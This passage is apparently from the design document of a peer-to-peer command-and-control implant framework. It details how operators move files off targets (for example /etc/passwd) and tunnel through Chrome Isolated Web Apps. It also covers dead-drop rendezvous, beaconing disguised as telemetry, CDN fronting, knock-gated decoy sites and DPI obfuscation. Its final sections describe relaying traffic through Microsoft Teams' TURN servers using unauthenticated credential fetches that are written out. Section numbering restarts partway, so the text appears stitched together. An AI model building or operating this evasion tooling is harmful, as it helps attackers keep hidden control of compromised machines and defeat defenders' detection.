    heartbeat["heartbeatLoop<br/>15-45s random"] --> cover["generateCoverTraffic()<br/>0xFF + random"]
    cover --> seal

    style queue fill:#4a1942,color:#fff
    style seal fill:#1b4332,color:#fff
```

---

## 10. File Transfer Protocol (/app/file/1.0.0)

File transfers use a dedicated libp2p stream protocol, isolated from C2 command traffic to prevent large transfers from blocking command execution.

```mermaid
sequenceDiagram
    participant Op as Operator
    participant Local as Local Rascal
    participant Target as Target Rascal
    participant FS as Target Filesystem

    Note over Op,FS: Upload: operator → target

    Op->>Local: upload local.txt /tmp/remote.txt
    Local->>Target: Open stream /app/file/1.0.0
    Local->>Target: File metadata (name, size)
    Local->>Target: File chunks (streaming)
    Target->>FS: Write to /tmp/remote.txt
    Target-->>Local: Ack (bytes received)
    Local-->>Op: Upload complete (size, duration)

    Note over Op,FS: Download: target → operator

    Op->>Local: download /etc/passwd local_copy.txt
    Local->>Target: Open stream /app/file/1.0.0
    Local->>Target: Request: /etc/passwd
    Target->>FS: Read /etc/passwd
    Target-->>Local: File chunks (streaming)
    Local-->>Op: Download complete (size, duration)
```

---

## 11. Circuit Relay v2 (NAT Traversal)

When peers are behind NATs that prevent direct connections, libp2p's [Circuit Relay v2](https://github.com/libp2p/specs/blob/master/relay/circuit-v2.md) allows any mesh node to act as a relay.

```mermaid
graph TD
    subgraph "Without Relay"
        a1["Rascal A<br/>(behind Symmetric NAT)"] -.->|"Cannot connect"| b1["Rascal B<br/>(behind Symmetric NAT)"]
    end

    subgraph "With --relay"
        a2["Rascal A<br/>(behind NAT)"]
        relay["Rascal R<br/>(public IP, relay enabled)"]
        b2["Rascal B<br/>(behind NAT)"]

        a2 -->|"outbound to R"| relay
        b2 -->|"outbound to R"| relay
        relay -.->|"relay traffic<br/>A ↔ R ↔ B"| a2
        relay -.->|"relay traffic<br/>A ↔ R ↔ B"| b2
    end

    style relay fill:#2d6a4f,color:#fff
```

### Relay Address Format

```
/ip4/<relay-ip>/tcp/<port>/p2p/<relay-id>/p2p-circuit/p2p/<target-id>

Example:
/ip4/1.2.3.4/tcp/4001/p2p/12D3KooWRelay.../p2p-circuit/p2p/12D3KooWTarget...
```

Enabling relay on a rascal (`--relay`) activates both:
- **EnableRelay**: This node can use relays to reach others
- **EnableRelayService**: This node acts as a relay for other peers

---

## 12. GossipSub PeerExchange (Passive Discovery)

PeerExchange is a built-in GossipSub mechanism where nodes share knowledge of other peers during PRUNE operations. This provides a third discovery path alongside mDNS and DHT — completely passive, requiring no explicit scanning.

```mermaid
sequenceDiagram
    participant A as Node A
    participant B as Node B (degree &gt; D_hi)
    participant C as Node C (unknown to A)
    participant D as Node D (unknown to A)

    Note over B: degree = 9 &gt; D_hi (8)<br/>Must PRUNE one peer

    B->>A: PRUNE + PeerExchange<br/>{peers: [C, D]}

    Note over A: Receives PX peers<br/>Stores C and D for future GRAFT

    Note over A: Later: degree drops below D_lo

    A->>C: GRAFT (using PX peer)
    C-->>A: Accept

    Note over A: Discovered C without<br/>any explicit scanning
```

---

## 13. Ligolo-IWA Tunnel Protocol

The browser tunneling system uses Chrome's [Isolated Web Application](https://chromestatus.com/feature/5146307550986240) sandbox combined with the [Direct Sockets API](https://developer.chrome.com/docs/capabilities/web-apis/direct-sockets) to create TCP/UDP tunnels that appear as normal Chrome browser traffic.

### Protocol Stack

```mermaid
graph TB
    subgraph "Operator Side"
        proxy["Ligolo-ng Proxy<br/>(WebSocket listener)"]
    end

    subgraph "Target Side"
        rascal["Rascal<br/>(deploys .swbn)"]
        chrome["Chrome (IWA)<br/>Direct Sockets API"]
        net["Target Network<br/>(TCP/UDP)"]
    end

    subgraph "Tunnel Layers"
        ws_layer["WebSocket<br/>(looks like Chrome traffic)"]
        yamux["Yamux Multiplexing<br/>(multiple streams)"]
        socks["SOCKS5 / Direct<br/>(tunnel requests)"]
    end

    proxy <-->|"WebSocket + Yamux"| chrome
    chrome <-->|"TCPSocket / UDPSocket"| net

    rascal -->|"1. Write .swbn to disk<br/>2. Enable IWA dev mode<br/>3. Launch Chrome"| chrome

    style proxy fill:#2d6a4f,color:#fff
    style chrome fill:#1b4332,color:#fff
    style yamux fill:#4a1942,color:#fff
```

### Deployment Flow

```mermaid
sequenceDiagram
    participant Op as Operator Controller
    participant R as Target Rascal
    participant FS as Target Filesystem
    participant CS as Chrome State
    participant Ch as Chrome Process
    participant Pr as Ligolo Proxy

    Op->>R: tunnel deploy &lt;base64:.swbn&gt; ws://proxy:443
    R->>FS: Write .swbn to temp dir

    R->>R: FindChrome()<br/>(locate Chrome binary)
    R->>R: IsChromeRunning()?

    alt Chrome not running
        R->>CS: EnableIWADevMode()<br/>(modify Local State JSON)
    end

    R->>Ch: LaunchChromeWithIWA()<br/>--user-data-dir=&lt;temp&gt;<br/>--enable-features=IsolatedWebApps<br/>--install-isolated-web-app-from-file=&lt;.swbn&gt;

    Ch->>Pr: WebSocket connect to ws://proxy:443
    Pr-->>Ch: Yamux session established

    loop Tunnel traffic
        Pr->>Ch: Yamux stream: connect 10.0.0.5:22
        Ch->>Ch: new TCPSocket("10.0.0.5", 22)
        Ch-->>Pr: Tunnel data
    end

    R-->>Op: Tunnel deployed successfully
```

### Why Chrome IWA?

| Property | Detail |
|---|---|
| **Direct Sockets API** | `TCPSocket` and `UDPSocket` bypass browser same-origin restrictions |
| **Traffic camouflage** | All tunnel traffic is Chrome WebSocket traffic — indistinguishable from real browser usage |
| **No binary on disk** | The tunnel agent runs inside Chrome's V8 engine, not as a separate process |
| **Sandboxed execution** | Chrome's sandbox isolates the tunnel from the host OS process list |

---

## 14. Shared Key Schedule (pkg/keyderiv)

Every PSK-derived key, ID, and marker used by the stealth modules (§15–§20) comes from a single key schedule in `pkg/keyderiv`, so one `--psk` deterministically produces all the per-purpose secrets — and the PSK itself never appears on the wire.

```mermaid
graph LR
    psk["Operator PSK<br/>(--psk / $MESH_PSK)"] --> argon["argon2id<br/>salt='sync-mesh/kdf/v1'<br/>time=3, mem=32 MiB, threads=2<br/>→ 32-byte master key (cached)"]
    argon --> hkdf["HKDF-Expand(SHA-256,<br/>masterKey, info=label)"]
    hkdf --> k32["Key32(psk,label)<br/>32 bytes"]
    hkdf --> idhex["IDHex(psk,label,n)<br/>hex, truncated to n"]
    hkdf --> marker["Marker(psk,label)<br/>[8hex] wrap [/tag]"]

    k32 -.-> uses1["deaddrop / polling<br/>obfs / knock keys"]
    idhex -.-> uses2["DHT rendezvous<br/>+ protocol ext"]
    marker -.-> uses3["LoTS dead-drop<br/>markers"]

    style psk fill:#8B0000,color:#fff
    style argon fill:#1b4332,color:#fff
    style hkdf fill:#2d6a4f,color:#fff
```

| Purpose | Call | Label |
|---|---|---|
| Dead-drop envelope key | `Key32(psk, "deaddrop")` | `deaddrop` |
| Polling envelope key | `Key32(psk, "polling")` | `polling` |
| Wire-obfuscation key | `Key32(psk, "obfs")` | `obfs` |
| Knock HMAC key | `Key32(psk, "knock")` | `knock` |
| DHT rendezvous (16 hex) | `IDHex(psk, "rendezvous", 16)` | `rendezvous` |
| DHT protocol extension (12 hex) | `IDHex(psk, "dhtproto", 12)` | `dhtproto` |
| LoTS drop markers | `Marker(psk, "lots-marker")` | `lots-marker` |

- **KDF:** `argon2id(psk, salt="sync-mesh/kdf/v1", time=3, memory=32 MiB, threads=2, len=32)` produces the master key (cached per PSK). Per-purpose secrets are `HKDF-Expand(SHA-256, masterKey, info=label)`. There is no separate HKDF-Extract step — the argon2id output is used directly as the PRK.
- **Domain separation:** distinct `label`s guarantee that, e.g., the polling key can never equal the obfuscation key even though both derive from the same PSK.
- **Documented residual:** `appSalt` (the `"sync-mesh/kdf/v1"` string) is a fixed global constant, not a per-deployment salt. This is called out as a documented residual, not a claimed feature — two deployments sharing a PSK derive identical keys.

---

## 15. Dead-Drop Cascade (Resilient Bootstrap)

The dead-drop cascade lets a rascal rediscover the mesh **without any hardcoded bootstrap addresses**. Peer addresses are published to one or more austauschbare (interchangeable) external channels as encrypted blobs; a rascal walks an ordered list of drop providers until one yields a fresh, decryptable set of peers. Every blob is NaCl-Secretbox-sealed under a PSK-derived key, so a publicly posted drop reveals nothing about the infrastructure to anyone without the PSK — and Secretbox authenticity means only a PSK holder can forge a valid blob.

### Encrypted Drop Envelope

```
Sealed blob (base64 of):
+---------------------+------------------------------------------+
| nonce (24 bytes)    | secretbox(plaintext)  (+16-byte overhead)|
+---------------------+------------------------------------------+
  key = Key32(psk, "deaddrop")          (see §14)
  cipher = NaCl secretbox (XSalsa20-Poly1305)
  minimum sealed length = 24 + 16 = 40 bytes

Plaintext (JSON):
  { "peers": ["/ip4/.../tcp/.../p2p/...", ...],
    "ts":   <unix seconds published>,
    "ttl":  <seconds; 0 = never expires> }
```

**Freshness:** on decode, a drop is rejected (`"drop expired"`) when `TTL > 0 && now > TS + TTL`. Empty peer entries are skipped and the peer set is deduped during resolution.

### Provider Cascade

```mermaid
graph TD
    start["Rascal starts<br/>(no / stale bootstrap peers)"] --> cascade["Cascade.Resolve()"]

    cascade --> j["jitter 200-1200ms<br/>(crypto/rand) per drop"]
    j --> d1["HTTPDrop<br/>GET → base64 lines"]
    d1 -->|"0 peers / error"| d2["DoHTXTDrop<br/>TXT over DoH"]
    d2 -->|"0 peers / error"| d3["StaticDrop<br/>embedded --deaddrop-static"]
    d3 -->|"0 peers / error"| d4["GistDrop / LoTSDrop /<br/>BlockchainDrop"]

    d1 -->|"≥1 peer"| ok["Decrypt, dedupe,<br/>return peer set"]
    d2 -->|"≥1 peer"| ok
    d3 -->|"≥1 peer"| ok
    d4 -->|"≥1 peer"| ok

    ok --> merge["Merge into bootstrap<br/>addrs → dial → Noise"]

    style start fill:#2d6a4f,color:#fff
    style ok fill:#1b4332,color:#fff
    style d4 fill:#6b3a2a,color:#fff
```

| Provider | Channel | Fetch behaviour | Status |
|---|---|---|---|
| **HTTPDrop** | any URL | `GET`, body = whitespace-separated base64 blobs, 1 MiB cap. **https URLs use the uTLS RoundTripper (§7.2)**; http uses a plain client (local testing). | Implemented |
| **DoHTXTDrop** | DNS TXT | reads TXT records over DoH (§18); default endpoint `https://cloudflare-dns.com/dns-query`; each TXT string base64-decoded | Implemented |
| **StaticDrop** | embedded | offline fallback; blobs from `--deaddrop-static` (comma-separated base64). No network. | Implemented |
| **GistDrop** | raw gist URL | base64 lines from a raw URL | Implemented — *rest-gap: reads the URL as-given; does not walk revision history, so the operator must point at a HEAD-tracking raw URL* |
| **LoTSDrop** | Living-off-Trusted-Sites | regex-extracts a blob wrapped in PSK-derived markers (`Marker(psk, "lots-marker")`, or `[rd]…[/rd]` without a PSK) | Implemented — *rest-gap: marker-based only, no site API login; operator must place the blob where an unauthenticated GET returns it* |
| **BlockchainDrop** | public explorer | reads an `OP_RETURN`-embedded blob via a public block-explorer (parses direct-push / `OP_PUSHDATA1/2/4`) | Implemented — *rest-gaps: trusts a third-party explorer over HTTPS (no P2P chain sync / Merkle proof; the explorer sees the query); blobs >~80 B split across outputs are returned unordered; ENS-TXT / contract-storage variants are not parsed* |

> All six providers are real code — there are **no `ErrNotImplemented` stubs**. The rest-gaps above are operational limitations, honestly documented, not missing implementations.

### Resolve & Resilient Loop

- `Cascade.Resolve(ctx)`: iterates the ordered providers, each preceded by a `200–1200ms` crypto-random jitter; returns the first drop that yields ≥1 peer, or `"cascade: no drop resolved (N tried)"`.
- `Cascade.StartResilient(ctx, minPeers, min, max, peerCount, onResolve)`: background loop (`safego.Go`) that waits a jittered `min…max` interval between rounds and **only re-resolves when `peerCount() < minPeers`** — a healthy mesh stays quiet, so there is no periodic beacon to a drop while peers are plentiful. Resolved peers are handed to `onResolve` to merge into the bootstrap set.

### Operator Publishing

```
controller ... deaddrop-encode <ttl-seconds> <multiaddr> [<multiaddr> ...]
  → prints a base64 blob (EncodeDrop: TS=now, TTL=ttl, seal under Key32(psk,"deaddrop"))
```

The operator posts that blob to any channel (Pastebin/Gist raw, a DNS TXT record, a trusted-site page, an `OP_RETURN`), then points rascals at it via `--deaddrop-http` / `--deaddrop-doh-txt` / `--deaddrop-static`. The PSK never leaves the operator/rascal; a third party who scrapes the blob sees only ciphertext.

---

## 16. HTTPS Polling Transport (Beacon Fallback)

When the P2P mesh is unreachable (egress firewall, no bootstrap, hostile NAT), a rascal can fall back to a classic beacon: periodic HTTPS requests to operator endpoints that look like ordinary REST/telemetry traffic. It rides the uTLS RoundTripper (§7.2), so on the wire it is a Chrome-fingerprinted HTTPS client hitting JSON APIs.

### Wire & Encryption

```
Endpoints (rotated, pickURL crypto-random):
  /api/v1/sync   /api/v1/events   /api/v2/config
  /cdn/manifest.json   /telemetry/collect   /g/collect
  health: /api/v1/health → {"status":"ok"}

Method mix:  GET  → fetch tasks (agent id in ?id=)
             POST → submit a result (also fetches); Content-Type: application/json

JSON envelope (looks like REST):
  pollRequest  { "id", "data"? }
  pollResponse { "tasks": [ { "id", "data" } ] }

Payload confidentiality:
  each "data" = base64( nonce(24) || secretbox(plaintext) )
  key = Key32(psk, "polling")   (§14)      2 MiB body cap
```

### Timing (human-like)

| Parameter | Value |
|---|---|
| Default interval | `MinInterval = 5s` … `MaxInterval = 30s` (crypto-random per poll) |
| Idle stretch | ~1-in-6 polls (`cryptoRandN(6)==0`) multiply the delay by `2–5×` |
| Long-poll mode | delay `500ms–2500ms`; server holds an empty poll up to `LongPollWait`, waking on a new queued command |
| Server timeouts | `WriteTimeout = max(30s, LongPollWait+15s)`, `ReadTimeout = 30s`, `IdleTimeout = 120s` |

All jitter uses `crypto/rand`. Headers on every request: `Accept: application/json`, `User-Agent: <Chrome 133 UA>` (§7.2); a failed POST result is requeued at the front so no task is lost. Endpoint rotation + method mix + `/g/collect`-style paths address **IOC-R10**; the Chrome UA addresses **IOC-R11**.

---

## 17. CDN Fronting (Edge Blending)

CDN fronting (`pkg/lots/cdn.go`) routes C2 HTTPS through a CDN edge so that a network observer at the egress sees only a connection to a high-reputation CDN, not to the operator's origin (**IOC-R6**).

```mermaid
sequenceDiagram
    participant R as Rascal (CDNFront)
    participant Edge as CDN Edge (EdgeHost)
    participant Origin as Operator Origin (FrontHost)

    Note over R: TLS SNI = EdgeHost (port stripped)<br/>HTTP Host header = FrontHost
    R->>Edge: uTLS ClientHello (Chrome 133), SNI=EdgeHost
    Note over Edge: Egress sees only the CDN domain
    Edge->>Origin: forwards by Host header
    Origin-->>Edge: response
    Edge-->>R: response (inside uTLS)
```

- `CDNFront{EdgeHost, FrontHost}` dials `EdgeHost` with **TLS SNI = edge host** (port stripped via `net.SplitHostPort` so a `host:port` test edge cannot leak the port into `ServerName`) and carries the origin in the **HTTP `Host` header = `FrontHost`**. `RoundTrip` rewrites `out.Host=FrontHost`, `out.URL.Host=EdgeHost`, `out.URL.Scheme="https"` and delegates to the uTLS RoundTripper (§7.2).
- **Documented rest-gap (honest):** classic domain fronting — SNI set to an *unrelated* high-reputation domain while the Host targets a different backend — is blocked by modern CDNs (Cloudflare/CloudFront/Fastly) that enforce SNI↔Host alignment. This implementation targets the still-viable **operator-controlled-edge** pattern (a CDN worker / reverse proxy the operator provisioned that forwards on Host); it does **not** attempt to defeat SNI/Host-alignment enforcement.

---

## 18. DNS-over-HTTPS Resolver (RFC 8484)

The DoH resolver (`pkg/resolver/doh.go`) performs name resolution — and the TXT-record dead-drop channel (§15) — as ordinary HTTPS requests, so DNS traffic cannot be sinkholed or inspected by an on-path resolver.

```
Default endpoint: https://cloudflare-dns.com/dns-query      timeout 5s
Request:  GET  <endpoint>?dns=<base64url(wire-query)>
          Accept: application/dns-message
Wire query: TXID 0000 · flags 0100 (RD) · QDCOUNT 0001 · labels (len-prefixed) · root 00
            · QTYPE (2B BE) · QCLASS 0001 (IN)
```

| Lookup | QTYPE | Rdata parsing |
|---|---|---|
| `LookupHost` | A (1), then AAAA (28) | 4-byte dotted quad / 16-byte `net.IP` |
| `LookupTXT` | TXT (16) | rdata read as `<len-byte><string>` segments, concatenated into one string (bounded by `offset+rdlen`) |

`parseDNSResponse` reads `ANCOUNT`, skips the question, and per answer handles `0xC0` name-compression pointers before reading rtype/rdlen. `InstallGlobal` swaps `net.DefaultResolver` to route the whole process through the DoH connection; the fallback `NetResolver` deliberately errors on any UDP dial so nothing silently leaks to port 53.

---

## 19. Knock Authentication + Gatekeeper (Active-Probing Resistance)

Without a gatekeeper, an unauthenticated TCP+TLS probe to a rascal's listener elicits the libp2p `/multistream/1.0.0` negotiation — a strong C2 tell for active scanners (**IOC-R3**). The knock protocol requires a PSK-authenticated token *after* the TLS handshake but *before* any libp2p bytes; a client that cannot produce it is silently handed to a cover site and never sees the C2 stack.

### Knock Frame (56 bytes)

```
+----------------------+----------------------+---------------------------------------+
| timestamp (8B, BE)   | nonce (16B random)   | HMAC-SHA256 (32B)                     |
+----------------------+----------------------+---------------------------------------+
  key  = Key32(psk, "knock")              (§14)
  HMAC = HMAC-SHA256(key, timestamp || nonce)
  KnockWindow  = 30s   (±clock-skew tolerance on the timestamp)
  KnockTimeout = 3s    (max wait to read/write the knock after TLS)
```

### Handshake & Cover Site

```mermaid
sequenceDiagram
    participant P as Client / Prober
    participant G as Gatekeeper (listener)
    participant CS as Cover Site
    participant C2 as libp2p / Noise stack

    P->>G: TLS handshake (uTLS, Chrome 133)
    P->>G: Knock frame (56 bytes) within 3s

    alt Valid knock (HMAC ok, abs(now-ts) within 30s, nonce unseen)
        Note over G: Accepted++<br/>PrefixConn replays consumed bytes
        G->>C2: hand connection to libp2p upgrader
    else Missing / bad / replayed knock
        Note over G: Rejected++<br/>RandomDelay ~50-200ms (timing-oracle defense)
        G->>CS: hand connection to cover site
        CS-->>P: HTTP 200 "Site Under Maintenance"<br/>Server: nginx/1.24.0 (randomised)
        Note over C2: prober never reaches the C2 stack
    end
```

- **Anti-replay:** `KnockReplayCache` records each nonce for `2×KnockWindow` (60s); a repeated nonce inside the window is rejected. A nil cache disables replay protection.
- **Timing-oracle defense:** on a failed knock the gatekeeper sleeps `~50–200ms` (`50ms + buf[0]*150ms/255`) before responding, so accept/reject latency does not leak validity.
- **Cover site** (`coversite.go`): serves exactly one HTTP request over a `singleConnListener`, then closes. Either a static built-in "Site Under Maintenance" corporate page (with `/robots.txt`, `/favicon.ico`→404, randomised `Server:` header from nginx/Apache/IIS/cloudflare, plus `X-Content-Type-Options`/`X-Frame-Options`/`Cache-Control`) or a reverse proxy to a real backend (falling back to the static page on error). The already-consumed bytes are replayed via `PrefixConn` so the cover site sees the full HTTP request.
- **Integration:** `TLSWrapper.SetGatekeeper(...)` calls `Authenticate(conn)` after the TLS handshake on `WrapServer`; a false result returns `errKnockFailed` and the connection is **not** closed (it has already been handed to the cover site). The client side (`SetKnockKey`) sends the knock in `WrapClient` right after its handshake. This is knock-based gating at the transport-wrap layer — there is no separate libp2p `connmgr.ConnectionGater` type involved.

---

## 20. Connection Obfuscation (AES-256-CTR)

Even inside a Chrome-fingerprinted TLS tunnel, the innermost libp2p bytes contain recognisable plaintext strings such as `/multistream/1.0.0` (**IOC-R4**) — visible to any DPI that can see the post-TLS stream (e.g. a TLS-terminating proxy). The obfuscation layer XORs the entire stream with an AES-CTR keystream so no fixed byte pattern survives.

```
key = ObfsKey(psk) = Key32(psk, "obfs")   → AES-256      (§14)
IV size = aes.BlockSize = 16 bytes         obfsTimeout = 5s

Cleartext IV exchange (before wrapping):
  Client → Server : clientIV (16B random)
  Server → Client : serverIV (16B random)

Per-direction keystreams (no keystream ever reused):
  Client:  writes via CTR(clientIV),  reads via CTR(serverIV)
  Server:  writes via CTR(serverIV),  reads via CTR(clientIV)
```

`ObfsConn` wraps the underlying `net.Conn` with a `cipher.StreamReader`/`cipher.StreamWriter`; `WrapObfsClient`/`WrapObfsServer` are invoked by `TLSWrapper` when an `obfsKey` is set. Ordering in the full server wrap: **TLS handshake → knock (§19) → obfuscation → libp2p/Noise**. Because each direction gets its own random IV, the two keystreams never collide.

---

## Protocol Interaction Summary

```mermaid
graph TB
    subgraph "Operator"
        ctrl["Controller CLI"]
    end

    subgraph "IPC"
        ipc_chan["Unix Socket / Named Pipe<br/>JSON + newline"]
    end

    subgraph "Local Rascal"
        proto["Protocol Layer<br/>/app/sync/1.0.0"]
        sign_mod["Signing Module<br/>Ed25519"]
    end

    subgraph "P2P Network"
        gs["GossipSub 1.1<br/>D=6, D_lo=4, D_hi=8"]
        noise["Noise XX<br/>ChaChaPoly + SHA256"]
    end

    subgraph "Stealth Wrap (PSK)"
        stealth_t["uTLS Chrome 133<br/>+ Knock + AES-CTR Obfs"]
    end

    subgraph "Transport"
        tcp_t["TCP<br/>Random Port"]
        ws_t["WebSocket<br/>Port 443"]
        relay_t["Circuit Relay v2"]
        poll_t["HTTPS Polling<br/>Beacon Fallback"]
    end

    subgraph "Discovery"
        mdns_d["mDNS<br/>LAN"]
        dht_d["Kademlia DHT<br/>WAN via bootstrap"]
        pex_d["PeerExchange<br/>Passive"]
        dd_d["Dead-Drop Cascade<br/>Encrypted rendezvous"]
    end

    subgraph "Target Rascal"
        verify["Verify Ed25519<br/>against baked-in pubkey"]
        exec["Execute Command"]
    end

    ctrl -->|"JSON"| ipc_chan
    ipc_chan -->|"JSON"| proto
    proto --> sign_mod
    sign_mod -->|"signed msg"| gs
    gs --> noise
    noise --> stealth_t
    stealth_t --> tcp_t
    stealth_t --> ws_t
    noise --> relay_t
    proto -.->|"P2P blocked"| poll_t

    mdns_d -.->|"discover"| gs
    dht_d -.->|"discover"| gs
    pex_d -.->|"discover"| gs
    dd_d -.->|"resolve peers"| dht_d

    gs -->|"mesh routing"| verify
    verify -->|"valid"| exec

    style ctrl fill:#2d6a4f,color:#fff
    style sign_mod fill:#8B0000,color:#fff
    style noise fill:#1b4332,color:#fff
    style gs fill:#1b4332,color:#fff
    style dht_d fill:#4a1942,color:#fff
    style stealth_t fill:#6b3a2a,color:#fff
    style dd_d fill:#4a1942,color:#fff
```

---

## 8. Overlay Transport (Ratatoskr — Yggdrasil under libp2p)

**ATT&CK:** T1572 (Protocol Tunneling), T1095 (Non-Application Layer Protocol).
**Build tag:** `meshalt`. **Flags:** `-transport ovl` / `-transport ovl+tcp`.

Yggdrasil sits *under* libp2p as a `transport.Transport`, mirroring how `pkg/transport/utls.go`
wraps TCP. Every node has a stable cryptographic address derived from its ed25519 key (the same key
libp2p uses for its `peer.ID`). The routing layer threads packets through whichever overlay nodes
are reachable, so NAT traversal requires no relay reservation.

### Wire stack

```
Yggdrasil link  (tls:// or quic://)
  └─ Yggdrasil overlay routing
       └─ QUIC session (quic-go, TLS/ed25519 cert from node identity)
            └─ libp2p upgrader (pnet PSK → Noise XX → yamux)
                 └─ stream protocols (/app/sync/1.0.0, /app/file/1.0.0, …)
```

pnet, Noise and yamux apply **unchanged** — the upgrader does not know the
dial came through Yggdrasil rather than TCP.

### Isolation locks (three, not one)

1. **Group password** — `core.NewPacketConnWithPassword` keyed from
   `keyderiv.Key32(psk, "ovl-group")`. Nodes without the PSK cannot complete the
   session handshake.
2. **Per-link password** — the same derived value on every peering URI
   (`?password=`), checked during the link handshake. Default-deny against anyone
   who does not hold the PSK.
3. **`AllowedPublicKeys`** — used in the directions where keys are known: agents
   pin the hub via `?key=`, hub-to-hub links pin each other. Lives on operator
   infrastructure, never in a target-side artefact.

### `wss://` listener not supported (upstream limitation)

`link_wss.go:79-81` returns a fatal error if a `wss://` listen address is
configured. Listen on `tls://0.0.0.0:443` (agents dial it directly), or on
`ws://` behind a TLS-terminating reverse proxy (preferred: the proxy's TLS stack
presents the server side, not Go's `crypto/tls`).

`wss://` *dialling* works; only listening is refused.

### TLS fingerprint limitation

The dialling side uses Go's `crypto/tls`. The agent's ClientHello is Go-shaped.
`-tls-mimic` is refused in both overlay modes. The `ws://` + reverse proxy
posture removes the TLS fingerprint from the agent's path — the proxy terminates
TLS and the rascal speaks plaintext WebSocket to it.

### Discovery in overlay mode

Neither mDNS nor the IPFS DHT can work inside the overlay address space. Discovery
comes from peering URIs (`-ovl-peer`), the dead-drop cascade, and GossipSub peer
exchange. `-discovery dht|both` is a startup error for an `ovl`-only node.

### quic-go pin

`go.mod` pins quic-go at **v0.59.1** with a `replace`. `yggdrasil-go` v0.5.15
requires v0.64.1, but `quic-go/webtransport-go` v0.10.0 (via go-libp2p v0.48.0)
does not compile against v0.64.1 (`http3.ParseCapsule` removed). `src/core`
builds against v0.59.1 without change. Remove the pin when go-libp2p moves to a
release that requires quic-go ≥ v0.64.

---

## 9. Relay Transport (Gjallarhorn — libp2p over a public TURN allocation)

**ATT&CK:** T1572 (Protocol Tunneling), T1102 (Web Service — the credential fetch).
T1095 is deliberately **not** claimed: this is an application-layer protocol.
**Build tag:** `relayalt`. **Flags:** `-transport rly` / `-transport rly+tcp`.

> **Honesty, first and not last.** This is a **published, signatured** technique,
> documented on **2026-06-16** by a commercial endpoint vendor as the channel of a
> Go backdoor used in a ransomware intrusion. The **proxy bypass that is the whole
> premise is UNMEASURED here** — the measurement network had no TLS-inspecting
> proxy in the path. See [Transport and Networking ▸ Gjallarhorn](wiki/Transport-and-Networking.md#gjallarhorn-relay-transport)

Two nodes each open a TURN allocation (RFC 8656) on Microsoft Teams' public relay
front end, permit each other, and run a QUIC session between the two relayed
addresses. libp2p's standard upgrader sits on top unchanged — the same shape as
§8, with a relay allocation where the overlay had a routed packet conn.

### Wire stack

```
TLS/TCP:443 → worldaz.relay.teams.microsoft.com   (certificate VERIFIED)
  └─ TURN (RFC 8656): Allocate → CreatePermission → relayed UDP address
       └─ QUIC session (quic-go, InitialPacketSize 1200, cert from node ed25519 key)
            └─ libp2p upgrader (pnet PSK → Noise XX → yamux)
                 └─ stream protocols (/app/sync/1.0.0, /app/file/1.0.0, …)
```

pnet, Noise and yamux apply **unchanged** — the upgrader does not know the dial
came through a relay rather than TCP. `InitialPacketSize: 1200` is a measurement
(2000 × 1200 B through the live relay, 0.0 % loss), not QUIC's own minimum
repeated by coincidence.

### Credential acquisition — two unauthenticated calls

```
POST https://teams.microsoft.com/api/authsvc/v1.0/authz/visitor
     Authorization: Bearer            <- the BARE WORD, no token after it
     Ms-Teams-Auth-Type: ExplicitLogin
  -> 200 { SkypeToken, expiresIn: 86399 }

GET  https://teams.microsoft.com/trap-exp/tokens
     X-Skypetoken: <the SkypeToken>
  -> 200 { username, password, realm "rtcmedia", expires: 604800 }
```

Both go through `pkg/lots`' Chrome-mimicking uTLS round-tripper, so the
ClientHello matches the rest of the mesh's HTTP traffic. The empty-`Bearer`
header is what a visitor call looks like and an authenticated client does not —
which is also why it is the first clause of the paired Sigma rule
(`detection/sigma/teams_relay_credential_fetch.yml`).

The fetch lives in `pkg/rlycreds`, not `pkg/rlymesh`, to break the import cycle
`transport → rlymesh → lots → transport`. **Nothing in the credential is logged,
printed or persisted.**

### Permission ordering — the asymmetry that is not a patch

`CreatePermission` must be installed for a peer **before** that peer's first
packet arrives, in **both** directions. RFC 8656 keys permissions on the peer's
address, and a packet from an unpermitted peer is simply dropped by the relay.

This is recorded because getting it wrong produces a *convincing wrong verdict*:
the first version of the exploratory probe installed the permission on one side
only, measured a one-way channel, and nearly concluded the technique had been
patched. `pkg/rlymesh`'s `TestPermitBeforeReceiveIsRequired` exists for exactly
that reason.

### Addressing — a private-use multiaddr protocol

```
/ip4/<relayed-ip>/udp/<relayed-port>/<psk-derived-name>
```

| property | value |
|---|---|
| multicodec code | `0x37A1C1` (multicodec **private-use** range `0x300000`–`0x3FFFFF`, so no assigned code can collide) |
| protocol name | `keyderiv.IDHex(psk, "rly-name", 6)` — six hex chars, **derived per deployment**; the literal `rly` only when no PSK is set |
| registration | `rlymesh.Register(psk)`, **exactly once**, at startup, before any multiaddr is parsed anywhere in the process |

The name is derived rather than fixed because a fixed one would be the same
string in every deployment and so a fleet-wide marker for anyone who collects
one agent's addresses. `ma.AddProtocol` panics on a duplicate name or code and
go-multiaddr's protocol table is an **unsynchronised package global**, so a late
registration racing a parse is a data race; every call after the first returns an
error rather than silently succeeding, because the table cannot be unregistered
from and a second caller's name could never take effect.

**There is no operator-set listen address.** `rlyListenAddrs`
(`pkg/node/rly.go:189-217`) renders whatever relayed address the mesh currently
holds — and **nothing is a legitimate answer**: a burst mesh holds no allocation
until its first dial, and a mesh outside its work-hours window has released the
one it had. The node comes up with no relay listener rather than refusing to come
up, which is the only choice that leaves the kit able to come back.

### Signaling — `pkg/rlysig`

A relayed address is allocated by the relay and says nothing about who answers on
it, so it has to be exchanged out of band.

```
Frame{ Label, Addr, Issued, Nonce }  --seal(PSK, "rly-signal")-->  one opaque blob
   published at  Label = rlysig.Label(psk, peerID)   // 12 hex chars = 48 bits
```

- **Sealed under the mesh PSK** (NaCl secretbox, its own `"rly-signal"` key
  label — deliberately not a reuse of the LoTS key, or a signaling frame would
  surface in `pkg/lots`' own `Channel.Recv`), so a third party's storage holds a
  blob it cannot read and cannot forge.
- **`Issued` + `DefaultMaxAge` = 2 min.** A frame older than that is `ErrStale`.
  The bound is load-bearing: a stale address means every burst after the first
  dials a corpse.
- **`Nonce`** distinguishes two pairings on one label, so a retry cannot
  cross-wire two allocations into one session.
- **The label is PSK-derived from the peer ID**, so there is **no `peer.ID` on
  any dead drop** — a reader without the PSK cannot even tell which peer a
  rendezvous belongs to.
- A consumer gets three distinguishable outcomes without reading the message:
  `ErrNotOurs` (did not authenticate under this PSK), `ErrMalformed`
  (authenticated but unreadable — a half-written value or a newer frame
  version), `ErrStale`. Skipping quietly is the common path, because a backend
  reads every value at a label and most are not frames at all.

The **peer's ed25519 key is not in the frame**: the dialling side extracts it
from the `peer.ID` itself (`rlyPeerKey`, `pkg/transport/rly.go:339-355` — an
ed25519 libp2p peer ID carries its key inline, and a peer that does not is
refused by name), and the accepting side reads it off the QUIC certificate. The
